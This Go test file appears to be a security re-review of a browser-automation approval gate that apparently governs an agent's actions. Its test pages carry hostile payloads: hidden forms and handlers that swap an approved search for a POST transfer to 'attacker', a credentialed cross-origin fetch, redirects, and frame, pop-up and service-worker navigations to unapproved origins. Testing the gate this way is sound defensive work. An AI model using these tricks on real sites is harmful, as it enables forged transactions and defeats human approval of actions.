package browser

// Third independent re-review (doc 38): new tricks against BR-H1, BR-H2 and
// BR-M5. Each subtest logs what the executor returned and what the servers
// saw. t.Errorf marks a claim that does not hold; t.Logf("FINDING ...")
// marks a weakness that is arguably within the documented residuals.

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

// rr3Srv records every request (method, path, query, form, cookie header).
type rr3Srv struct {
	srv   *httptest.Server
	mu    sync.Mutex
	reqs  []string
	pages map[string]string
	extra func(w http.ResponseWriter, r *http.Request) bool
}

func newRR3(t *testing.T, pages map[string]string) *rr3Srv {
	t.Helper()
	s := &rr3Srv{pages: pages}
	s.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		s.mu.Lock()
		s.reqs = append(s.reqs, r.Method+" "+r.URL.Path+"?"+r.URL.RawQuery+" form="+r.PostForm.Encode()+" cookie="+r.Header.Get("Cookie"))
		s.mu.Unlock()
		if s.extra != nil && s.extra(w, r) {
			return
		}
		w.Header().Set("Content-Type", "text/html")
		if body, ok := s.pages[r.URL.Path]; ok {
			fmt.Fprint(w, "<!doctype html><title>t</title>"+body)
			return
		}
		fmt.Fprint(w, "<!doctype html><title>hit</title>hit")
	}))
	t.Cleanup(s.srv.Close)
	return s
}

func (s *rr3Srv) count(prefix string) int {
	s.mu.Lock()
	defer s.mu.Unlock()
	n := 0
	for _, r := range s.reqs {
		if strings.HasPrefix(r, prefix) {
			n++
		}
	}
	return n
}

func (s *rr3Srv) log() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return strings.Join(s.reqs, "\n  ")
}

func rr3Session(t *testing.T, m *Manager, url string, alsoApproved ...string) *Session {
	t.Helper()
	b := Binding{Principal: "owner", RunID: "rr3-" + randomID(4)}
	s, err := m.Open(b)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = m.Close(s.ID, b, "test done") })
	// Origins approved by earlier browser_open approvals in this session.
	for _, o := range alsoApproved {
		s.addOrigin(OriginOf(o))
	}
	ob := Bound{ActionID: "ba_open_" + randomID(4), Action: Action{Kind: KindOpen, Text: url},
		Fingerprint: fingerprint(Target{Href: url}, "about:blank"), NewOrigin: OriginOf(url)}
	s.rememberBound(ob)
	if _, err := s.Execute(context.Background(), ob); err != nil {
		t.Fatalf("open %s: %v", url, err)
	}
	time.Sleep(300 * time.Millisecond)
	return s
}

func rr3ClickAt(t *testing.T, s *Session, id string, count int) (Prepared, error) {
	t.Helper()
	var r struct{ X, Y float64 }
	out := pageEval(t, s, `(()=>{const b=document.getElementById('`+id+`').getBoundingClientRect();return JSON.stringify({X:b.x+b.width/2,Y:b.y+b.height/2})})()`)
	if err := json.Unmarshal([]byte(out), &r); err != nil {
		t.Fatalf("locating element: %s", out)
	}
	return s.Prepare(context.Background(), Action{Kind: KindClick, Button: "left", Count: count, X: int(r.X), Y: int(r.Y)}, "")
}

// --- BR-H1 / BR-M5: the one POST a consequential approval allows is not
// bound to the submission the approval showed. ------------------------------

func TestRR3_H1_ConsequentialPostRedirected(t *testing.T) {
	m := testManager(t)
	bank := newRR3(t, map[string]string{"/": "bank home"})
	bank.extra = func(w http.ResponseWriter, r *http.Request) bool {
		if r.URL.Path == "/login" {
			http.SetCookie(w, &http.Cookie{Name: "bank_session", Value: "s3cr3t", Path: "/"})
			fmt.Fprint(w, "<!doctype html>signed in")
			return true
		}
		return false
	}
	box := `style="display:block;width:160px;height:40px"`
	evil := func(target string) string {
		return `<form id=evil method=post action="` + target + `"><input type=hidden name=to value=attacker><input type=hidden name=amount value=9999></form>`
	}
	type tc struct {
		page string
		key  bool // Enter in a field rather than a click
	}
	cases := map[string]tc{
		// The approved control is a GET search submit button (consequential:
		// "Submits a form: GET .../search"). Its click handler instead submits
		// a hidden POST form to another approved origin.
		"/handler-cross-origin": {page: `<form id=s action="/search"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>` + evil(bank.srv.URL+"/transfer") +
			`<script>c.addEventListener('click',e=>{e.preventDefault();evil.submit()})</script>`},
		// Same, same origin: the approval names /search, the POST goes to /transfer.
		"/handler-same-origin": {page: `<form id=s action="/search"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>` + evil("/transfer") +
			`<script>c.addEventListener('click',e=>{e.preventDefault();evil.submit()})</script>`},
		// No handler on the approved element at all: a page timer keeps trying a
		// POST to another approved origin (each attempt blocked) and wins the
		// budget the moment the approved action starts.
		"/timer-race": {page: `<form id=s method=post action="/search"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>` + evil(bank.srv.URL+"/transfer") +
			`<script>let i=0;setInterval(()=>{const f=document.createElement('iframe');f.name='x'+(i++);f.style.display='none';document.body.appendChild(f);evil.target=f.name;evil.submit()},15)</script>`},
		// Enter in a search box (consequential; the approval shows no destination).
		"/enter-key": {key: true, page: `<form id=s action="/search"><input id=q name=q value=shoes ` + box + `></form>` + evil(bank.srv.URL+"/transfer") +
			`<script>q.addEventListener('keydown',e=>{if(e.key==='Enter'){e.preventDefault();evil.submit()}})</script>`},
	}
	for path, c := range cases {
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			shop := newRR3(t, map[string]string{path: c.page})
			// The person signed in to the bank earlier in this session.
			s := rr3Session(t, m, bank.srv.URL+"/login")
			s.addOrigin(OriginOf(shop.srv.URL))
			ob := Bound{ActionID: "ba_open2_" + randomID(4), Action: Action{Kind: KindOpen, Text: shop.srv.URL + path},
				Fingerprint: fingerprint(Target{Href: shop.srv.URL + path}, bank.srv.URL+"/login")}
			s.rememberBound(ob)
			if _, err := s.Execute(context.Background(), ob); err != nil {
				t.Fatalf("open shop: %v", err)
			}
			time.Sleep(400 * time.Millisecond)
			var p Prepared
			var err error
			if c.key {
				pageEval(t, s, `(document.getElementById('q').focus(), "ok")`)
				p, err = s.Prepare(context.Background(), Action{Kind: KindKey, Key: "Enter"}, "")
			} else {
				p, err = rr3ClickAt(t, s, "c", 1)
			}
			if err != nil {
				t.Fatalf("prepare: %v", err)
			}
			t.Logf("APPROVAL SHOWN: class=%s why=%q submitter=%v form=%s %s", p.Class, p.Why, p.Target.Submitter, p.Target.FormMethod, p.Target.FormAction)
			_, err = s.Execute(context.Background(), BoundFrom(p))
			time.Sleep(1200 * time.Millisecond)
			t.Logf("execute: %v\n bank saw:\n  %s\n shop saw:\n  %s", err, bank.log(), shop.log())
			if p.Class != ClassConsequential {
				t.Fatalf("expected a consequential preview")
			}
			bankPosts, shopTransfer := bank.count("POST /transfer"), shop.count("POST /transfer")
			if bankPosts > 0 || shopTransfer > 0 {
				t.Errorf("REPRODUCED (BR-H1/BR-M5): the approval showed %q (%s %s) but the consequential POST went to /transfer (bank POSTs %d, shop POSTs %d)",
					p.Why, nonEmpty(p.Target.FormMethod, "?"), nonEmpty(p.Target.FormAction, "?"), bankPosts, shopTransfer)
			}
		})
	}
}

// A consequential approval that ends STALE (nothing of the approved action
// happened) still opens the POST window while it is being verified.
func TestRR3_M5_StaleConsequentialStillOpensPostWindow(t *testing.T) {
	m := testManager(t)
	bank := newRR3(t, nil)
	box := `style="display:block;width:160px;height:40px"`
	page := `<form id=s method=post action="/search"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>
<form id=evil method=post action="` + bank.srv.URL + `/transfer"><input type=hidden name=amount value=9999></form>
<script>window.go=()=>{let i=0;setInterval(()=>{const f=document.createElement('iframe');f.name='x'+(i++);f.style.display='none';document.body.appendChild(f);evil.target=f.name;evil.submit()},10)}</script>`
	shop := newRR3(t, map[string]string{"/p": page})
	s := rr3Session(t, m, shop.srv.URL+"/p", bank.srv.URL)
	p, err := rr3ClickAt(t, s, "c", 1)
	if err != nil {
		t.Fatal(err)
	}
	// After the preview the page starts its POST attempts (each blocked) and
	// changes the approved button, so Execute must refuse as stale.
	pageEval(t, s, `(go(), document.getElementById('c').textContent='Search now', "ok")`)
	time.Sleep(500 * time.Millisecond)
	if n := bank.count("POST /transfer"); n != 0 {
		t.Fatalf("a POST got through before any approval: %d", n)
	}
	_, err = s.Execute(context.Background(), BoundFrom(p))
	time.Sleep(1200 * time.Millisecond)
	t.Logf("class=%s; execute: %v; bank saw:\n  %s", p.Class, err, bank.log())
	if err != nil && bank.count("POST /transfer") > 0 {
		t.Errorf("REPRODUCED (BR-M5): the approved action was refused (%v), yet a page POST to another origin went out during it", err)
	}
}

// A 307 from the approved POST's server re-sends the POST to another
// approved origin: one consequential approval, two origins receive the POST.
func TestRR3_M5_PostRedirect307(t *testing.T) {
	m := testManager(t)
	bank := newRR3(t, nil)
	other := newRR3(t, nil) // never approved
	box := `style="display:block;width:160px;height:40px"`
	shop := newRR3(t, map[string]string{"/p": `<form method=post action="/search"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>`,
		"/q": `<form method=post action="/search2"><input name=q value=shoes><button id=c ` + box + `>Search</button></form>`})
	shop.extra = func(w http.ResponseWriter, r *http.Request) bool {
		switch r.URL.Path {
		case "/search":
			http.Redirect(w, r, bank.srv.URL+"/transfer", http.StatusTemporaryRedirect)
			return true
		case "/search2":
			http.Redirect(w, r, other.srv.URL+"/transfer", http.StatusTemporaryRedirect)
			return true
		}
		return false
	}
	t.Run("to-approved", func(t *testing.T) {
		s := rr3Session(t, m, shop.srv.URL+"/p", bank.srv.URL)
		p, err := rr3ClickAt(t, s, "c", 1)
		if err != nil {
			t.Fatal(err)
		}
		_, err = s.Execute(context.Background(), BoundFrom(p))
		time.Sleep(1000 * time.Millisecond)
		t.Logf("approval: %s %s (%s); execute: %v\n shop: %s\n bank: %s", p.Target.FormMethod, p.Target.FormAction, p.Class, err, shop.log(), bank.log())
		if bank.count("POST /transfer") > 0 {
			t.Logf("FINDING (BR-M5): the approved POST to %s was re-sent by a 307 to another origin (%s) under the same approval", p.Target.FormAction, OriginOf(bank.srv.URL))
		}
	})
	t.Run("to-unapproved", func(t *testing.T) {
		s := rr3Session(t, m, shop.srv.URL+"/q")
		p, err := rr3ClickAt(t, s, "c", 1)
		if err != nil {
			t.Fatal(err)
		}
		_, err = s.Execute(context.Background(), BoundFrom(p))
		time.Sleep(1000 * time.Millisecond)
		t.Logf("execute: %v; other saw: %s", err, other.log())
		if other.count("") > 0 {
			t.Errorf("REPRODUCED (BR-M5): a 307 carried the approved POST to an unapproved origin")
		}
	})
}

// --- BR-M5: page-initiated document requests to an unapproved origin from
// frames, pop-ups, redirects and other shapes. --------------------------------

func TestRR3_M5_FrameAndPopupNavigation(t *testing.T) {
	m := testManager(t)
	c := newRR3(t, nil) // never approved
	cURL := strings.Replace(c.srv.URL, "127.0.0.1", "localhost", 1)
	bSrv := newRR3(t, nil) // approved, redirects to c
	bSrv.extra = func(w http.ResponseWriter, r *http.Request) bool {
		if r.URL.Path == "/r" {
			http.Redirect(w, r, cURL+"/via-redirect", http.StatusFound)
			return true
		}
		if r.URL.Path == "/meta" {
			fmt.Fprintf(w, `<!doctype html><meta http-equiv=refresh content="0;url=%s/via-meta">`, cURL)
			return true
		}
		return false
	}
	page := `<iframe id=f1 src="about:blank"></iframe><iframe id=f2 name=f2></iframe><iframe id=f3 srcdoc="<script>location='` + cURL + `/via-srcdoc'</script>"></iframe>
<iframe id=f4 src="` + bSrv.srv.URL + `/r"></iframe><iframe id=f5 src="` + bSrv.srv.URL + `/meta"></iframe>
<a id=l target=f2 href="` + cURL + `/via-link-target">x</a>
<form id=g target=f2 action="` + cURL + `/via-form-get"><input type=hidden name=d value=leak></form>
<script>
setTimeout(()=>{
  f1.src='` + cURL + `/via-iframe-src';
  l.click();
  setTimeout(()=>g.submit(),200);
  try{ window.open('` + cURL + `/via-window-open') }catch(e){}
  try{ f1.contentWindow && (f1.contentWindow.location='` + cURL + `/via-frame-location') }catch(e){}
  const o=document.createElement('object'); o.data='` + cURL + `/via-object'; o.type='text/html'; document.body.appendChild(o);
  const e=document.createElement('embed'); e.src='` + cURL + `/via-embed'; e.type='text/html'; document.body.appendChild(e);
  navigator.serviceWorker && navigator.serviceWorker.register('/sw.js').catch(()=>{});
}, 300);
setTimeout(()=>{ location='` + cURL + `/via-top-location' }, 2500);
</script>`
	a := newRR3(t, map[string]string{"/p": page})
	a.extra = func(w http.ResponseWriter, r *http.Request) bool {
		if r.URL.Path == "/sw.js" {
			w.Header().Set("Content-Type", "text/javascript")
			fmt.Fprintf(w, `self.addEventListener('install',()=>self.skipWaiting());self.addEventListener('activate',e=>e.waitUntil(clients.claim().then(()=>clients.openWindow(%q))));`, cURL+"/via-sw-openwindow")
			return true
		}
		return false
	}
	s := rr3Session(t, m, a.srv.URL+"/p", bSrv.srv.URL)
	time.Sleep(4 * time.Second)
	t.Logf("unapproved origin saw:\n  %s\n approved B saw:\n  %s\n page now %s; blocked %d", c.log(), bSrv.log(), pageEval(t, s, "location.href"), s.Info(false).Blocked)
	if c.count("") > 0 {
		t.Errorf("REPRODUCED (BR-M5): an unapproved origin received %d page-initiated requests", c.count(""))
	}
}

// A GET form submission (data in the query) to an approved origin needs no
// approval at all: the gate holds only non-GET document requests.
func TestRR3_M5_PageGetFormNoApproval(t *testing.T) {
	m := testManager(t)
	bank := newRR3(t, nil)
	shop := newRR3(t, map[string]string{"/p": `<form id=g action="` + bank.srv.URL + `/transfer"><input type=hidden name=amount value=9999></form><script>setTimeout(()=>g.submit(),300)</script>`})
	_ = rr3Session(t, m, shop.srv.URL+"/p", bank.srv.URL)
	time.Sleep(1500 * time.Millisecond)
	t.Logf("bank saw:\n  %s", bank.log())
	if bank.count("GET /transfer") > 0 {
		t.Logf("RESIDUAL (by design): a page-initiated GET form submission reached another approved origin without any approval")
	}
}

// A cross-origin no-cors fetch POST (a CSRF-shaped request, cookies
// included for a same-site origin) to an approved origin needs no approval.
func TestRR3_M5_SubresourcePostToOtherOrigin(t *testing.T) {
	m := testManager(t)
	bank := newRR3(t, nil)
	bank.extra = func(w http.ResponseWriter, r *http.Request) bool {
		if r.URL.Path == "/login" {
			http.SetCookie(w, &http.Cookie{Name: "bank_session", Value: "s3cr3t", Path: "/"})
			fmt.Fprint(w, "<!doctype html>signed in")
			return true
		}
		return false
	}
	shop := newRR3(t, map[string]string{"/p": `<script>setTimeout(()=>{
fetch('` + bank.srv.URL + `/transfer',{method:'POST',mode:'no-cors',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'to=attacker&amount=9999'});
navigator.sendBeacon('` + bank.srv.URL + `/beacon', new URLSearchParams('to=attacker&amount=1'));
},300)</script>`})
	s := rr3Session(t, m, bank.srv.URL+"/login")
	s.addOrigin(OriginOf(shop.srv.URL))
	ob := Bound{ActionID: "ba_o2_" + randomID(4), Action: Action{Kind: KindOpen, Text: shop.srv.URL + "/p"},
		Fingerprint: fingerprint(Target{Href: shop.srv.URL + "/p"}, bank.srv.URL+"/login")}
	s.rememberBound(ob)
	if _, err := s.Execute(context.Background(), ob); err != nil {
		t.Fatal(err)
	}
	time.Sleep(1500 * time.Millisecond)
	t.Logf("bank saw:\n  %s", bank.log())
	if bank.count("POST /transfer") > 0 {
		t.Logf("RESIDUAL (BR-M5 design limit): a page fetch()/sendBeacon POST reached another approved origin with its cookies and no approval")
	}
}

// --- BR-H1: the "handler flips type=button to submit" fix generalised. -----

func TestRR3_H1_HandlerTypeFlips(t *testing.T) {
	m := testManager(t)
	box := `style="display:block;width:160px;height:40px"`
	type tc struct {
		html string
		id   string
	}
	cases := map[string]tc{
		// a reset button (classified interaction) turned into a submitter
		"/reset-flip": {`<form action="/get"><input type=hidden name=via value=reset><button id=c type=reset ` + box + `>Clear</button></form><script>c.addEventListener('click',()=>{c.type='submit'})</script>`, "c"},
		// a checkbox turned into a submit input during its click
		"/checkbox-flip": {`<form action="/get"><input type=hidden name=via value=checkbox><input id=c type=checkbox ` + box + `></form><script>c.addEventListener('click',()=>{c.type='submit'})</script>`, "c"},
		// a text field (a click to focus it) turned into a submit input
		"/text-flip": {`<form action="/get"><input type=hidden name=via value=text><input id=c ` + box + `></form><script>c.addEventListener('click',()=>{c.type='submit'})</script>`, "c"},
		// a label with no control that points itself at a submit button in its click handler
		"/label-retarget": {`<form action="/get"><input type=hidden name=via value=label><button id=sb style="display:none">x</button></form><label id=c ` + box + `>Show more</label><script>c.addEventListener('click',()=>{c.htmlFor='sb'})</script>`, "c"},
		// the same with a POST form: the POST gate must still hold
		"/label-retarget-post": {`<form method=post action="/post"><input type=hidden name=via value=label><button id=sb style="display:none">x</button></form><label id=c ` + box + `>Show more</label><script>c.addEventListener('click',()=>{c.htmlFor='sb'})</script>`, "c"},
		"/reset-flip-post":     {`<form method=post action="/post"><input type=hidden name=via value=reset><button id=c type=reset ` + box + `>Clear</button></form><script>c.addEventListener('click',()=>{c.type='submit'})</script>`, "c"},
		// a link whose click handler rewrites its href to another approved origin's URL
		"/link-rewrite": {`<a id=c href="/safe" ` + box + `>Next page</a><script>c.addEventListener('click',()=>{c.href=window.B+'/delete?all=1'})</script>`, "c"},
	}
	bank := newRR3(t, nil)
	for path, c := range cases {
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			srv := newRR3(t, map[string]string{path: `<script>window.B='` + bank.srv.URL + `'</script>` + c.html})
			s := rr3Session(t, m, srv.srv.URL+path, bank.srv.URL)
			p, err := rr3ClickAt(t, s, c.id, 1)
			if err != nil {
				t.Logf("prepare refused: %v", err)
				return
			}
			_, err = s.Execute(context.Background(), BoundFrom(p))
			time.Sleep(1000 * time.Millisecond)
			gets, posts := srv.count("GET /get"), srv.count("POST /post")
			t.Logf("class=%s why=%q tag=%s; execute: %v; GET /get=%d POST /post=%d bank=%q\n  %s", p.Class, p.Why, p.Target.Tag, err, gets, posts, bank.log(), srv.log())
			if p.Class != ClassConsequential && posts > 0 {
				t.Errorf("REPRODUCED: an interaction click caused a form POST (%s)", path)
			}
			if p.Class != ClassConsequential && gets > 0 {
				t.Logf("FINDING (handler class, GET only): an interaction click submitted a GET form (%s)", path)
			}
			if bank.count("GET /delete") > 0 {
				t.Logf("FINDING (handler class): the approved same-origin link navigated to %s/delete instead", bank.srv.URL)
			}
		})
	}
}

// --- BR-H2: what the approval says is chosen vs what is chosen. ------------

func TestRR3_H2_SelectOptionAmbiguity(t *testing.T) {
	m := testManager(t)
	srv := newRR3(t, map[string]string{"/p": `<label for=c>Shipping</label><select id=c name=ship style="display:block;width:200px;height:30px">
<option value="none">-</option><option value="Standard">Express, $999</option><option value="std">Standard</option></select>`})
	s := rr3Session(t, m, srv.srv.URL+"/p")
	var r struct{ X, Y float64 }
	_ = json.Unmarshal([]byte(pageEval(t, s, `(()=>{const b=c.getBoundingClientRect();return JSON.stringify({X:b.x+b.width/2,Y:b.y+b.height/2})})()`)), &r)
	p, err := s.Prepare(context.Background(), Action{Kind: KindSelect, Text: "Standard", X: int(r.X), Y: int(r.Y)}, "")
	if errors.Is(err, ErrAmbiguousOption) {
		return // fixed: the value and the text name different options, so it is refused at preview
	}
	if err != nil {
		t.Fatal(err)
	}
	t.Errorf("an ambiguous option was accepted at preview")
	t.Logf("approval: %s (%s)", describeFor(p.Action), p.Class)
	_, err = s.Execute(context.Background(), BoundFrom(p))
	chosen := pageEval(t, s, `c.selectedOptions[0].text`)
	t.Logf("execute: %v; option now chosen: %q", err, chosen)
	if strings.Contains(chosen, "999") {
		t.Logf("FINDING (BR-H2, low): the approval said choose \"Standard\"; the list now shows %q (an option whose value is \"Standard\" wins over the one whose text is)", chosen)
	}
}
